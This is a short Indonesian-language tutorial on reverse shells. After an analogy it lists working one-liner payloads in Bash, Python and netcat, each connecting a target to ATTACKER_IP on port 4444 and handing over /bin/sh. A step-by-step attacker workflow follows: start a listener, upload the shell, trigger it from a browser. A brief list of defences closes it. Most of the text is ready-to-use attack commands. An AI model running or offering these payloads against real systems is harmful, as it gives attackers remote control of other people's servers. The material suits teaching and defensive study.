# 🔌 Reverse Shell

## Apa itu?
Membuat server target terkoneksi KEMBALI ke komputer attacker, memberikan kontrol penuh.

## Analogi
Forward shell = kamu menelepon customer service (kamu akses mereka).
Reverse shell = customer service menelepon KAMU (mereka akses kamu). Kamu tetap dapat kontrol!

## Jenis Reverse Shell

### Bash
```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

### Python
```python
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### Netcat (nc)
```bash
nc -e /bin/sh ATTACKER_IP 4444
```

## Workflow
1. Attacker: `nc -lvp 4444` (listen)
2. Upload reverse shell ke target
3. Akses reverse shell di browser
4. Attacker mendapat shell!

## Pertahanan
- ✅ **Egress filtering** — block outbound connection
- ✅ **Network segmentation**
- ✅ **IDS/IPS** — detect anomalous connections
